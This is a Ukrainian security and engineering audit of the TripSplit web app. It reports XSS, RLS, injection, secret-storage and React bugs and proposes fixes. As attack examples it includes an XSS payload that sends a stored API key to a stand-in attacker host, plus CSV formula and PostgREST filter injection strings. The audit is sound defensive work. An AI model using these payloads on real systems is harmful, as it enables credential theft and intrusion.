# Повний аудит безпеки, оптимізації, UI/UX та банк ідей розвитку TripSplit

**Дата аудиту:** 17 листопада 2026  
**Базовий коміт:** `2a9526d` (`main`)  
**Обсяг кодової бази:** ~20 078 рядків коду в `src/` (компоненти React 19, TypeScript, Tailwind CSS 3.4, Supabase SQL міграція) + `929 KB` зібраного JS-бандлу (`dist/assets/index-CZu7AESk.js`) та `77 KB` CSS (`dist/assets/index-DyoUOszb.css`).

> Цей документ є результатом повного сканування всіх вихідних файлів проєкту, конфігурацій, стилів, SQL-схеми та клієнтської логіки. Усі зауваження мають точні посилання на файли й рядки для швидкого виправлення.

---

## Зміст

1. [Зведення: матриця ризиків та пріоритетів](#1-зведення-матриця-ризиків-та-пріоритетів)
2. [Слабкі місця в безпеці (Security Audit)](#2-слабкі-місця-в-безпеці-security-audit)
3. [Критичні баги React, цілісності даних та математики](#3-критичні-баги-react-цілісності-даних-та-математики)
4. [Загальна оптимізація: продуктивність, бандл, стилі, UX та доступність](#4-загальна-оптимізація-продуктивність-бандл-стилі-ux-та-доступність)
5. [План технічного оздоровлення (поетапно)](#5-план-технічного-оздоровлення-поетапно)
6. [Банк продуктових та інженерних ідей («TripSplit Next»)](#6-банк-продуктових-та-інженерних-ідей-tripsplit-next)

---

## 1. Зведення: матриця ризиків та пріоритетів

| Код | Категорія | Проблема | Рівень | Ключове місце |
|-----|-----------|----------|--------|---------------|
| **SEC-01** | Безпека (XSS) | Stored XSS через сирий `innerHTML` на мапі | **Критичний** | `src/components/ItineraryMap.tsx:134-149` |
| **SEC-02** | Безпека (БД / RLS) | Неповні RLS-політики, витік ПД/карт у `profiles`, самопідтвердження дружби, `SECURITY DEFINER` без `search_path` | **Критичний** | `supabase/migrations/001_initial_schema.sql:60-256` |
| **BUG-01** | Стабільність React | Порушення Rules of Hooks у 10 з 16 модалок (`if (!isOpen)` перед хуками) | **Критичний** | `src/components/modals/*.tsx` |
| **BUG-02** | Стабільність React | Відсутній глобальний `ErrorBoundary` — будь-який збій дає білий екран | **Критичний** | `src/main.tsx`, `src/App.tsx` |
| **SEC-03** | Приватність / Шеринг | Публічні `#share=` / `?share=` URL передають у відкритому Base64 паролі Wi-Fi, коди кейбоксів і номери карток | **Високий** | `src/domain/tripSharing.ts:16-88` |
| **SEC-04** | Безпека (API / БД) | PostgREST Filter Injection та Wildcard DoS через інтерполяцію в `.or()` | **Високий** | `src/domain/friendsService.ts:90, 248-250` |
| **SEC-05** | Безпека (Секрети) | Gemini API ключ у відкритому `localStorage` + передача через URL `?key=` | **Високий** | `src/domain/geminiService.ts:15, 157` |
| **SEC-06** | Безпека (Посилання) | Відсутня перевірка схеми URL (`https://`) + фішинг-підміна під «Оплатити в Monobank» | **Високий** | `VaultTab.tsx:305`, `SettlementsTab.tsx:339`, `ManageParticipantsModal.tsx:448` |
| **BUG-03** | Цілісність балансу | Видалення учасника з витратами ламає нульову суму балансу | **Високий** | `src/store/useTripStore.ts:307-317` |
| **BUG-04** | Валютна математика | Змішування базової валюти й USD у `convertAmount()` при крос-конвертації | **Високий** | `src/domain/currencyRates.ts:90-92` |
| **BUG-05** | Мобільний UX (LAN) | Падіння `navigator.clipboard.writeText` на `http://` (LAN / WebView) без `try/catch` | **Високий** | `SettlementsTab.tsx:64`, `VaultTab.tsx:56`, `VaultQuickWidget.tsx:15`, `ExportReportModal.tsx:59` |
| **OPT-01** | Продуктивність | Монолітний JS-бандл `929 KB` (`951.06 KB` Vite build) без `React.lazy` і code splitting | **Високий** | `src/App.tsx`, `vite.config.ts` |
| **OPT-02** | Стилізація CSS | Класи Tailwind v4 / плагінів у проєкті на Tailwind v3.4 не генерують жодного CSS | **Високий** | `tailwind.config.js`, 15+ компонентів |
| **SEC-07** | Безпека (Експорт) | CSV Formula Injection (CWE-1236) при експорті в Excel / Google Sheets | **Середній** | `src/domain/dataPortability.ts:51-56` |
| **SEC-08** | Валідація імпорту | Відсутня перевірка `vaultItems`, `itinerary`, `settlements`, лімітів розміру при імпорті JSON/URL | **Середній** | `src/domain/dataPortability.ts:200-325` |

---

## 2. Слабкі місця в безпеці (Security Audit)

### 2.1 [SEC-01] Stored XSS у попапах інтерактивної мапи — **КРИТИЧНИЙ**
* **Де:** [`src/components/ItineraryMap.tsx:134-149`](file:///Users/jeremi/TripSplit/src/components/ItineraryMap.tsx#L134-L149)
* **Суть:** Текст із даних подорожі (`item.title`, `item.location`, `item.time`, `item.dayNumber`, `item.costEstimate`, `item.id`) вставляється напряму в шаблонний рядок для `popupContent.innerHTML`:
  ```ts
  popupContent.innerHTML = `
    ...
    <h4>${item.title}</h4>
    ${item.location ? `<p>📍 ${item.location}</p>` : ''}
  `;
  ```
* **Сценарій атаки:** Зловмисник формує `#share=...` посилання або JSON-файл бекапу (поле `itinerary` в `importTripFromJson` зараз взагалі не очищається), де `title` містить `<img src=x onerror="fetch('https://attacker.tld/?k='+localStorage.getItem('tripsplit_gemini_api_key'))">`. Користувач відкриває посилання, переходить у «Маршрут & Мапа» — і виконується довільний JavaScript.
* **Наслідки:** Повна компрометація `localStorage` та сесії: крадіжка API-ключа Gemini, токенів Supabase Auth, банківських карток, IBAN та паролів із Сейфу подорожі.
* **Як виправити:** Побудувати DOM-вміст попапа виключно через `document.createElement` + `textContent` (або безпечну утиліту `escapeHtml`), без `innerHTML` для користувацьких даних. Додати клік-обробник напряму через `button.addEventListener('click', ...)`, не покладаючись на `document.getElementById` з довільним `item.id`.

---

### 2.2 [SEC-02] Прогалини в схемі та RLS-політиках Supabase — **КРИТИЧНИЙ**
* **Де:** [`supabase/migrations/001_initial_schema.sql:60-256`](file:///Users/jeremi/TripSplit/supabase/migrations/001_initial_schema.sql#L60-L256)
* **Виявлено 5 проблем одночасно:**
  1. **Таблиці без жодної RLS-політики (рядки 193-195):** Для `trip_members`, `expenses` та `vault_items` виконано `ALTER TABLE ... ENABLE ROW LEVEL SECURITY`, але не створено жодного `CREATE POLICY`. За замовчуванням у PostgreSQL це означає повну заборону (deny-all) — клієнт не зможе ані читати, ані писати ці таблиці. А якщо додати наївні взаємні `EXISTS` між `trips` і `trip_members`, PostgreSQL впаде з `infinite recursion detected in policy`.
  2. **Масовий витік персональних і платіжних даних у `profiles` (рядки 198-201):**
     `CREATE POLICY "Profiles are viewable by authenticated users" ON public.profiles FOR SELECT TO authenticated USING (true);`
     Будь-який зареєстрований користувач може через Supabase REST API запросити `SELECT email, card_number, iban, payment_link, bank_name FROM profiles` і вивантажити базу всіх користувачів із їхніми e-mail, картками та IBAN.
  3. **Самоприйняття запитів у друзі (`friendships`, рядки 219-222):**
     Політика `FOR UPDATE USING (auth.uid() = user_id OR auth.uid() = friend_id)` без `WITH CHECK` дозволяє відправнику (`user_id`) самому виконати `UPDATE friendships SET status = 'accepted'` для власного запиту, примусово додавши себе в друзі без згоди іншої людини (`friend_id`)! Також відсутня симетрична унікальність пари `(LEAST(user_id, friend_id), GREATEST(user_id, friend_id))` — можливі дублікати `A→B` і `B→A`.
  4. **Відсутність перевірки дружби при додаванні у `trip_members`:** Коли з'являться політики для `trip_members`, важливо обмежити вставку/редагування виключно `owner` (або `editor`), а приймання/відхилення запрошення (`invite_status`) — лише самому запрошеному `auth.uid() = user_id`.
  5. **Функція тригера `handle_new_user()` (рядки 60-86):** Оголошена як `SECURITY DEFINER`, але без `SET search_path = public, pg_temp` (класичний вектор атаки search_path shadowing у PostgreSQL). Крім того, якщо користувач передасть ненормалізований або зайнятий `username` в `raw_user_meta_data`, тригер впаде і заблокує реєстрацію.
* **Як виправити:**
  * Розділити профілі на публічну проєкцію (`public_profiles` view або таблиця з `id, username, full_name, avatar_color, avatar_url, bio`) та приватні поля (`email, card_number, iban, payment_link`), доступні лише власнику (`auth.uid() = id`) та через RPC / захищений view учасникам спільної подорожі чи прийнятим друзям.
  * Для `friendships UPDATE` розділити ролі: `friend_id` може змінювати `status` з `'pending'` на `'accepted' | 'declined'`, або на рівні RPC-функції `respond_to_friend_request`. Додати `CREATE UNIQUE INDEX idx_friendships_pair ON public.friendships (LEAST(user_id, friend_id), GREATEST(user_id, friend_id));`.
  * Для доступу до `trips`/`trip_members` використати `SECURITY DEFINER` хелпер `is_trip_member(p_trip_id UUID)` із `SET search_path = public, pg_temp`, щоб уникнути нескінченної рекурсії RLS, і прописати повні політики для `trip_members`, `expenses`, `vault_items` (плюс створити таблиці `itinerary_items`, `packing_items`, `settlements`, що описані в специфікації, але відсутні в міграції 001).

---

### 2.3 [SEC-03] Витік чутливих секретів у `#share=` та `?share=` URL — **ВИСОКИЙ**
* **Де:** [`src/domain/tripSharing.ts:16-88`](file:///Users/jeremi/TripSplit/src/domain/tripSharing.ts#L16-L88), [`src/components/modals/ShareTripModal.tsx:273`](file:///Users/jeremi/TripSplit/src/components/modals/ShareTripModal.tsx#L273)
* **Суть:** Функція `encodeTripToShareString` серіалізує **весь** об'єкт `Trip`, включно з:
  * `vaultItems`: паролі від Wi-Fi, PIN-коди кейбоксів і дверей, номери бронювань, телефони господарів, посилання;
  * `participants`: повні 16-значні номери банківських карток, IBAN, e-mail.
* **Чому це небезпечно:** Base64 — це кодування, а не шифрування. Посилання копіюються у чати, скріншотяться як QR-коди, осідають в історії браузера та прев'ю месенджерів. А в `extractSharedTripFromUrl` (рядки 80-84) додатково підтримується `?share=...` у query string — query-параметри передаються на HTTP-сервери, CDN та у логи веб-аналітики! При цьому інтерфейс у `ShareTripModal` пише «Повна конфіденційність», що вводить користувача в оману.
* **Як виправити:**
  * Прибрати `?share=` (залишити виключно `#share=`, бо fragment не надсилається в HTTP-запитах).
  * За замовчуванням у шеринг не включати `vaultItems` (або дати вибір чекбоксами: «Додати коди Сейфу / номери карток») і додати опціональне шифрування Web Crypto API (`AES-GCM` за PIN-кодом поїздки) перед переходом у Base64url.

---

### 2.4 [SEC-04] PostgREST Filter Injection та Wildcard DoS — **ВИСОКИЙ**
* **Де:** [`src/domain/friendsService.ts:90, 248-250`](file:///Users/jeremi/TripSplit/src/domain/friendsService.ts#L90)
* **Суть:** Користувацький рядок `q` напряму підставляється в PostgREST `.or()`:
  ```ts
  .or(`username.ilike.%${q}%,full_name.ilike.%${q}%`)
  ```
  Аналогічно у `removeFriend`:
  ```ts
  .or(`and(user_id.eq.${currentUserId},friend_id.eq.${friendId}),...`)
  ```
* **Сценарій атаки:** Якщо `q` містить спецсимволи PostgREST (`,`, `(`, `)`, `.`), зловмисник може змінити логіку запиту — наприклад, ввести `a,email.ilike.%gmail%` і робити перебір по колонці `email` або ламати синтаксис фільтра. Символи `%` та `_` у `ILIKE` дають змогу навантажувати БД важкими регулярними пошуками.
* **Як виправити:** Санітизувати `q` (дозволити лише `[a-zа-яіїєґ0-9_\s-]` та екранувати `%`/`_`) або перенести пошук у PostgreSQL RPC функцію (`search_public_profiles(p_query TEXT)`) з параметризованим запитом і обмеженням `LIMIT 10`. Перед викликом `removeFriend` перевіряти формат UUID регулярним виразом.

---

### 2.5 [SEC-05] API-ключ Gemini у відкритому `localStorage` та у URL-параметрах — **ВИСОКИЙ**
* **Де:** [`src/domain/geminiService.ts:15-46, 157`](file:///Users/jeremi/TripSplit/src/domain/geminiService.ts#L15-L46)
* **Суть:**
  1. Ключ користувача (`AIzaSy...`) зберігається в `localStorage['tripsplit_gemini_api_key']`. Будь-яка XSS-вразливість або стороннє розширення браузера може миттєво прочитати його та використати за рахунок квоти/білінгу користувача.
  2. У `getAvailableModels(apiKey)` ключ передається в query string: `https://.../v1beta/models?key=${encodeURIComponent(apiKey)}`, через що він світиться в мережевих логах і проксі.
* **Як виправити:**
  * Для запиту моделей передавати ключ у HTTP-заголовку `x-goog-api-key`, а не в URL.
  * Додати чекбокс «Зберігати лише на час сесії» (`sessionStorage`) замість `localStorage`, а в перспективі перенести виклики Gemini на Supabase Edge Function, де ключ взагалі не потрапляє на клієнт (із rate limiting на користувача).

---

### 2.6 [SEC-06] Невалідовані зовнішні посилання та ризик фішингу в оплатах — **ВИСОКИЙ**
* **Де:** [`VaultTab.tsx:305`](file:///Users/jeremi/TripSplit/src/components/VaultTab.tsx#L305), [`SettlementsTab.tsx:339-345`](file:///Users/jeremi/TripSplit/src/components/SettlementsTab.tsx#L339-L345), [`ManageParticipantsModal.tsx:448`](file:///Users/jeremi/TripSplit/src/components/modals/ManageParticipantsModal.tsx#L448), [`UserProfileModal.tsx:238`](file:///Users/jeremi/TripSplit/src/components/modals/UserProfileModal.tsx#L238)
* **Суть:**
  1. У `SettlementsTab.tsx:344` будь-який `toPerson.paymentLink` незалежно від домену рендериться кнопкою з текстом **«Оплатити в Monobank»**. Учасник спільної поїздки або автор імпортованого JSON може підкласти туди `https://phishing-mono.example`!
  2. У `VaultTab.tsx:305` посилання `item.url` не проходить валідацію протоколу (потенційні `javascript:`, `data:`, `file:`) при збереженні/імпорті.
  3. У `rel="noreferrer"` бажано завжди явно вказувати `rel="noopener noreferrer"`.
* **Як виправити:** Створити єдину утиліту `sanitizeExternalUrl(raw?: string): string | null`, яка дозволяє виключно `https:` (та `http:` за потреби), а для платіжних лінків відображає реальний hostname на кнопці (напр., `Оплатити (${hostname})`) або позначає перевірені домени (`send.monobank.ua`, `privat24.ua`, `pumb.ua`).

---

### 2.7 [SEC-07] CSV Formula Injection (`CWE-1236`) — **СЕРЕДНІЙ**
* **Де:** [`src/domain/dataPortability.ts:51-56`](file:///Users/jeremi/TripSplit/src/domain/dataPortability.ts#L51-L56)
* **Суть:** `escapeCsvField` перевіряє лише коми, лапки та переноси рядка. Якщо в назві витрати, нотатці, імені учасника чи назві поїздки стоїть рядок на кшталт `=cmd|'/C calc'!A0` або `+HYPERLINK(...)` (що починається з `=`, `+`, `-`, `@`, `\t`, `\r`), при відкритті експортованого `.csv` у Excel або Google Sheets табличний процесор інтерпретує його як формулу.
* **Як виправити:** У `escapeCsvField` якщо trimmed значення (або перший символ) починається з `[=+\-@\t\r]`, додавати префікс одинарної лапки `'` всередині екранованого поля (`"'..."`). Також додавати UTF-8 BOM `\uFEFF` на старті CSV, щоб Excel коректно відкривав українську кирилицю без "кракозябр".

---

### 2.8 [SEC-08] Неповна валідація імпорту JSON та URL-шерингу — **СЕРЕДНІЙ**
* **Де:** [`src/domain/dataPortability.ts:200-325`](file:///Users/jeremi/TripSplit/src/domain/dataPortability.ts#L200-L325)
* **Суть:** `importTripFromJson` перевіряє верхні поля `Trip`, `participants` і `expenses`, але:
  * взагалі **не валідує** структури `vaultItems`, `itinerary`, `packingList`, `settlements`, `budget`, `groupKitty`, `customExchangeRates`;
  * не перевіряє обмеження розміру файлу/рядка, ліміти довжини рядків чи кількості елементів (масив з 50 000 елементів повісить UI і зламає `localStorage`);
  * не перевіряє скінченність чисел (`Number.isFinite`, `exchangeRateToBase > 0`, діапазон координат `lat ∈ [-90, 90]`, `lng ∈ [-180, 180]`);
  * у рядку 296 при формуванні `expenses[].tripId` викликається новий `Date.now()` замість присвоєного `trip.id` (рядок 276) — ID не збігаються.
* **Як виправити:** Описати жорстку схему валідації (напр. з використанням легкої декларативної перевірки або Zod) для всіх підсутностей `Trip`, додати ліміт розміру JSON (напр. 2 МБ) та виправити незбіг `tripId`.

---

### 2.9 [SEC-09] Аутентифікація: TOCTOU при `signUp`, offline fallback та брак CSP — **СЕРЕДНІЙ**
* **Де:** [`src/context/AuthContext.tsx:101-112, 148-171, 199-218`](file:///Users/jeremi/TripSplit/src/context/AuthContext.tsx#L101-L218), [`index.html`](file:///Users/jeremi/TripSplit/index.html)
* **Суть:**
  1. У `AuthContext.tsx:148-156` перед `auth.signUp` клієнт перевіряє `profiles` на зайнятість `username`. Але користувач іще **не автентифікований** (роль `anon`), тоді як RLS у `001_initial_schema.sql:199` дозволяє `SELECT` тільки `TO authenticated`. Перевірка тихо повертає порожній результат, а потім падає в тригері бази даних на `UNIQUE` constraint із незрозумілою помилкою БД.
  2. У `AuthContext.tsx:102-112` `getSession()` не має `.catch()` / `.finally()`, тож при мережевій помилці `loading` може залишитись `true`.
  3. У локальному режимі `signOut()` викликає `saveLocalProfile(null)` (рядок 217), повністю видаляючи профіль із `localStorage` — повторно увійти під тим самим email через «Вхід» вже неможливо.
  4. У `index.html` відсутній мета-тег або заголовок хостингу `Content-Security-Policy` (CSP), `Referrer-Policy` та `X-Content-Type-Options`.

---

## 3. Критичні баги React, цілісності даних та математики

### 3.1 [BUG-01] Масове порушення React Rules of Hooks у 10 із 16 модалок — **КРИТИЧНИЙ**
Виявлено через статичний аналіз усіх файлів у `src/components/modals/`: наступні компоненти містять ранній вихід `if (!isOpen) return null;` **до** виклику `useState` / `useMemo` / `useEffect` / `useAuth`:
1. [`CreateTripModal.tsx:77`](file:///Users/jeremi/TripSplit/src/components/modals/CreateTripModal.tsx#L77) (`if (!isOpen) return null;` перед 15+ `useState` і `useMemo`)
2. [`AddExpenseModal.tsx:30`](file:///Users/jeremi/TripSplit/src/components/modals/AddExpenseModal.tsx#L30) (перед 10 `useState`)
3. [`ManageParticipantsModal.tsx:48`](file:///Users/jeremi/TripSplit/src/components/modals/ManageParticipantsModal.tsx#L48) (перед `useAuth`, 9 `useState`, `useEffect`)
4. [`CurrencyRatesModal.tsx:35`](file:///Users/jeremi/TripSplit/src/components/modals/CurrencyRatesModal.tsx#L35) (перед 5 `useState`)
5. [`SetBudgetModal.tsx:30`](file:///Users/jeremi/TripSplit/src/components/modals/SetBudgetModal.tsx#L30) (перед 5 `useState`)
6. [`AddItineraryModal.tsx:15`](file:///Users/jeremi/TripSplit/src/components/modals/AddItineraryModal.tsx#L15) (перед 6 `useState`)
7. [`AddPackingItemModal.tsx:25`](file:///Users/jeremi/TripSplit/src/components/modals/AddPackingItemModal.tsx#L25) (перед 4 `useState`)
8. [`ExportReportModal.tsx:22`](file:///Users/jeremi/TripSplit/src/components/modals/ExportReportModal.tsx#L22) (перед `useState`)
9. [`TripSwitcherModal.tsx:43`](file:///Users/jeremi/TripSplit/src/components/modals/TripSwitcherModal.tsx#L43) (перед `useState`)
10. [`DataPortabilityModal.tsx:45`](file:///Users/jeremi/TripSplit/src/components/modals/DataPortabilityModal.tsx#L45) (перед трьома `useCallback` на рядках 86, 93, 98)

* **Наслідок:** У `App.tsx:369-490` усі модалки постійно змонтовані з `isOpen={false}`. Коли користувач відкриває будь-яку з цих 10 модалок (`isOpen` змінюється з `false` на `true`), кількість хуків у компоненті стрибкоподібно зростає з 0 до N — React кидає фатальну помилку `Rendered more hooks than during the previous render` і падає!
* **Як виправити:** Або перенести всі `if (!isOpen) return null;` **нижче** всіх хуків (а ще краще — рендерити модалку умовно в `App.tsx`: `{isOpen && <Modal ... />}` плюс `key={trip.id}`, що автоматично скидає форму при відкритті та при перемиканні поїздки і не тримає зайві компоненти в пам'яті).

### 3.2 [BUG-02] Відсутність `ErrorBoundary` — **КРИТИЧНИЙ**
У [`main.tsx`](file:///Users/jeremi/TripSplit/src/main.tsx) та [`App.tsx`](file:///Users/jeremi/TripSplit/src/App.tsx) немає жодного React ErrorBoundary. Будь-яка неперехоплена помилка (пошкоджений `localStorage`, збій у Leaflet, збій рендера) залишає користувача перед порожнім екраном без можливості скинути або експортувати дані.

### 3.3 [BUG-03] Порушення балансу при видаленні учасника
* **Де:** [`src/store/useTripStore.ts:307-317`](file:///Users/jeremi/TripSplit/src/store/useTripStore.ts#L307-L317), [`src/domain/calculator/balanceEngine.ts:36-46`](file:///Users/jeremi/TripSplit/src/domain/calculator/balanceEngine.ts#L36-L46)
* **Суть:** `removeParticipant(id)` видаляє учасника з `trip.participants`, не перевіряючи, чи прив'язані до нього витрати (`paidById`), частки (`splits`), погашення (`settlements`) або речі (`assignedToParticipantId`). У результаті `calculateBalances` ігнорує цього учасника, баланс перестає бути нульовим (гроші «зникають» або з'являються з повітря), а в `SettlementsTab` з'являються порожні імена.
* **Рішення:** Заборонити видалення учасника з активними фінансовими записами (показувати попередження з пропозицією перепризначити його витрати або позначити як «Архівний / вибув») і очищати `assignedToParticipantId` у чек-листі.

### 3.4 [BUG-04] Помилка в крос-конвертації валют `convertAmount()`
* **Де:** [`src/domain/currencyRates.ts:90-92`](file:///Users/jeremi/TripSplit/src/domain/currencyRates.ts#L90-L92)
* **Суть:** Коли жодна з валют `from` / `to` не дорівнює `baseCurrency`:
  ```ts
  const fromRate = (baseCurrency && customRates?.[from]) || getDefaultRateToBase(from, 'USD');
  const toRate = (baseCurrency && customRates?.[to]) || getDefaultRateToBase(to, 'USD');
  return (amount * fromRate) / toRate;
  ```
  Якщо `baseCurrency === 'UAH'` і користувач задав власний курс `customRates.EUR = 45`, а переводить `EUR -> USD`, то `fromRate = 45` (виражений у **UAH**!), а `toRate = 1` (виражений у **USD**!). Результат множиться в 45 разів (`10 EUR = 450 USD`).
* **Рішення:** Коли є `baseCurrency`, приводити ОБИДВІ валюти через `getTripExchangeRate(trip, from)` та `getTripExchangeRate(trip, to)` до `baseCurrency` (одна база), і ділити їх між собою.

### 3.5 [BUG-05] Падіння `navigator.clipboard.writeText` у non-HTTPS контексті
* **Де:** [`SettlementsTab.tsx:64`](file:///Users/jeremi/TripSplit/src/components/SettlementsTab.tsx#L64), [`VaultTab.tsx:56`](file:///Users/jeremi/TripSplit/src/components/VaultTab.tsx#L56), [`VaultQuickWidget.tsx:15`](file:///Users/jeremi/TripSplit/src/components/VaultQuickWidget.tsx#L15), [`ExportReportModal.tsx:59`](file:///Users/jeremi/TripSplit/src/components/modals/ExportReportModal.tsx#L59)
* **Суть:** На відміну від `ShareTripModal.tsx`, ці 4 компоненти викликають `navigator.clipboard.writeText(...)` без перевірки наявності `navigator.clipboard` та без `try/catch`. При відкритті сайту по локальній мережі (напр. з телефону на `http://172.20.10.10:5173/`) у безпековому контексті HTTP `navigator.clipboard` дорівнює `undefined`, що викликає неперехоплений `TypeError`.
* **Рішення:** Винести єдиний хелпер `copyToClipboard(text)` з `navigator.clipboard?.writeText` + fallback через тимчасовий `<textarea>` + `document.execCommand('copy')` + toast-повідомлення.

### 3.6 [BUG-06] Захардкоджений символ `₴` замість реальної валюти поїздки
Якщо подорож створена в `EUR`, `USD`, `PLN` або `GBP`, інтерфейс у десятках місць усе одно показує `₴`:
* [`OverviewTab.tsx:268, 272`](file:///Users/jeremi/TripSplit/src/components/OverviewTab.tsx#L268) (віджет спільної каси)
* [`ExpensesTab.tsx:172, 176`](file:///Users/jeremi/TripSplit/src/components/ExpensesTab.tsx#L172)
* [`ExpensesAnalytics.tsx:129, 148, 151, 172, 259, 299, 354`](file:///Users/jeremi/TripSplit/src/components/ExpensesAnalytics.tsx#L129)
* [`ExportReportModal.tsx:37, 38, 49, 98, 118, 125, 156`](file:///Users/jeremi/TripSplit/src/components/modals/ExportReportModal.tsx#L37)
* [`GroupKittyWidget.tsx:144, 355, 359, 382, 441`](file:///Users/jeremi/TripSplit/src/components/GroupKittyWidget.tsx#L144)
* [`ItineraryTab.tsx:228`](file:///Users/jeremi/TripSplit/src/components/ItineraryTab.tsx#L228), [`ItineraryMap.tsx:141`](file:///Users/jeremi/TripSplit/src/components/ItineraryMap.tsx#L141), [`AddItineraryModal.tsx:130`](file:///Users/jeremi/TripSplit/src/components/modals/AddItineraryModal.tsx#L130)

### 3.7 [BUG-07..09] Інші логічні помилки, виявлені під час сканування
1. **Дрейф % в `AddExpenseModal.tsx:55-60`:** Початкові частки `Math.round(100 / count)` для 3 учасників дають `[33, 33, 33] = 99%`, через що кнопка збереження одразу заблокована при переході на «Відсотки (%)». Перемикання з `%` на `Точні суми` залишає в полях старі числа (33 замість `amount / N`). Очищення поля курсу `rateToBase` ставить `0`, а `balanceEngine.ts:32` при `exchangeRateToBase <= 0` мовчки підставляє `1` (1 EUR = 1 UAH!).
2. **Штучна лінійна крива Burn-Down (`src/domain/calculator/budgetEngine.ts:186-201`):** Крива «Факт» будується рівномірним діленням `totalSpent / daysElapsed`, а не по реальних датах чеків (`exp.date`). `calculateDaysElapsed` рахує лише дні з чеками (якщо були чеки в День 1 і День 5, то `daysElapsed = 2` замість `5`, що штучно завищує burn-rate у 2.5 рази). Також `Math.abs` у `calculateTripDurationDays` приховує помилку, якщо `endDate < startDate`.
3. **Розсинхрон гарячих клавіш і вкладок (`useKeyboardShortcuts.ts:27-58` vs `Navbar.tsx:58-68`):** У шапці 5-та вкладка — «Сейф & Квитки» (`vault`), а клавіша `5` відкриває «Витрати» (`expenses`); клавіша `9` відкриває `vault`, хоча 9-та вкладка — «Напрямки» (`ideas`).
4. **Клавіша `Esc` не закриває нові модалки (`App.tsx:193-208`):** `handleCloseModals` не скидає `isAuthOpen`, `isUserProfileOpen`, `isFriendsOpen`, хоча `hasOpenModal` їх перевіряє.
5. **Застарілий ID демо-поїздки на лендінгу (`LandingPage.tsx:32`):** Перевіряється `trip.id === 'demo-karpaty'`, але в `demoData.ts:4` ID дорівнює `'trip-karpaty-2026'`. Умова завжди хибна.
6. **Неузгоджені ID при створенні / імпорті поїздки:**
   * `CreateTripModal.tsx:192, 221, 232` викликає `Date.now()` тричі окремо: при зміні мілісекунди `itinerary[0].tripId` не збігається з `newTrip.id`.
   * `App.tsx:137-146`: при повторному відкритті того ж `#share=` посилання `decodeTripFromShareString` -> `importTripFromJson` завжди генерує новий випадковий ID, тож перевірка `trips.some((t) => t.id === incoming.id)` ніколи не спрацьовує, створюючи клони щоразу.
7. **Мертві гілки в новому соцмодулі:**
   * `FriendsModal.tsx:268-271` ігнорує `{ error }` від `sendFriendRequest` і завжди показує «Відправлено».
   * `friendsService.ts:98-104, 130-134` у локальному режимі шукає тільки серед уже доданих друзів (список яких порожній), тож у Local Mode неможливо протестувати додавання друга.
   * `ManageParticipantsModal.tsx:123-128` при запрошенні друга додає лише його ім'я (`onAddParticipant(friend.fullName)`), втрачаючи його `id`, `avatarColor`, картку та IBAN.
   * `UserProfileModal.tsx:217`: дрібна одруківка в плейсхолдері `"Monobank / Приват / ПУМБand"`.

---

## 4. Загальна оптимізація: продуктивність, бандл, стилі, UX та доступність

### 4.1 Продуктивність і розмір бандлу
1. **Монолітний JS-чанк `951.06 kB` (~`929 KB` на диску, `246.72 KB` gzip):**
   * Відсутні `React.lazy()` та динамічні `import()`. На головну сторінку (Landing Page) одразу тягнуться Leaflet (мапа), `@google/generative-ai`, `@supabase/supabase-js`, `qrcode` та всі 16 модалок!
   * **Оптимізація:** Винести у ліниві чанки `ItineraryTab` (тягне Leaflet), `CreateTripModal` (тягне Gemini SDK та SmartBudgetPlanner), `ShareTripModal` (`qrcode`), `ExportReportModal`, `DataPortabilityModal`, `AuthModal` / `UserProfileModal` / `FriendsModal`, а також налаштувати `manualChunks` у `vite.config.ts` (`vendor-react`, `vendor-map`, `vendor-supabase`, `vendor-ai`). Це зменшить стартовий бандл у 2–3 рази.
2. **Невикористовувані залежності в `package.json`:** `clsx` і `tailwind-merge` встановлені, але жодного разу не імпортовані в `src/` (перевірено `grep`). Їх слід видалити або використовувати через хелпер `cn()`.
3. **Битий favicon та відсутність реального PWA / Service Worker:**
   * `index.html:5` посилається на `/vite.svg`, але папки `public/` не існує (браузер отримує 404).
   * Попри позиціонування «100% Офлайн-доступ» (особливо для Сейфу з паролями та квитками), відсутній `manifest.webmanifest` та Service Worker (`vite-plugin-pwa`). Якщо користувач закриє вкладку без інтернету в горах або в потязі, сторінка не завантажиться!
4. **Зайві перепідписки та обчислення:**
   * У `App.tsx:210-223` у `useKeyboardShortcuts` щорендерно передаються нові стрілкові функції (`onOpenAddExpense`, `onCloseModals` тощо), через що `useEffect` на кожну зміну стану знімає і знову вішає глобальний `keydown` listener на `window`. Варто тримати хендлери в `useRef`.
   * У `useTripStore.ts:148-154` на кожну мутацію виконується синхронний `JSON.stringify(trips)` і `localStorage.setItem` без debounce і без реакції на `QuotaExceededError`. Також відсутня синхронізація між вкладками через `window.addEventListener('storage', ...)` — відкриття у двох вкладках перезаписує дані.

### 4.2 Непрацюючі CSS-класи (Tailwind v3.4 vs v4)
Емпірична перевірка зібраного файлу `dist/assets/index-DyoUOszb.css` показала, що такі класи, використані в десятках компонентів, **відсутні в згенерованому CSS** (бо проєкт на Tailwind CSS `3.4.17` без плагінів `tailwindcss-animate` / `tailwind-scrollbar`):
* `backdrop-blur-xs` (на всіх 16 модалках — бекдроп без розмиття; у v3 це `backdrop-blur-sm`)
* `shadow-xs`, `shadow-2xs` (відсутні тіні на картках і кнопках; у v3 — `shadow-sm`)
* `focus:outline-hidden` (у v3 — `focus:outline-none`)
* `animate-in`, `fade-in`, `zoom-in-95` (модальні анімації не працюють; у `index.css` визначений лише `.animate-fade-in-up`)
* `scrollbar-none` (`Navbar.tsx`, `ItineraryMap.tsx`, `VaultTab.tsx` — скролбари не ховаються без CSS-правила)
* `bg-neutral-850` (`AddExpenseModal.tsx:361`), `bg-amber-500/2` (`VaultTab.tsx:106`) — неіснуючі токени в палітрі v3.

### 4.3 UX, Доступність (Accessibility) та Мобільний інтерфейс
1. **10 блокуючих нативних `alert()` / `confirm()`** (`useTripStore.ts`, `VaultTab.tsx`, `ExpensesTab.tsx`, `GroupKittyWidget.tsx`, `ManageParticipantsModal.tsx`, `CreateTripModal.tsx`, `TripSwitcherModal.tsx`, `ShareTripModal.tsx`) — псують візуальну цілісність, погано працюють у мобільних WebView і не дозволяють зробити «Скасувати (Undo)».
2. **Доступність (WCAG 2.1):**
   * Усі 16 модалок не мають `role="dialog"`, `aria-modal="true"`, `aria-labelledby`, focus trap і повернення фокусу на кнопку-тригер після закриття, а також закриття по кліку поза вікном (backdrop click) та блокування прокрутки `body` (`overflow-hidden`).
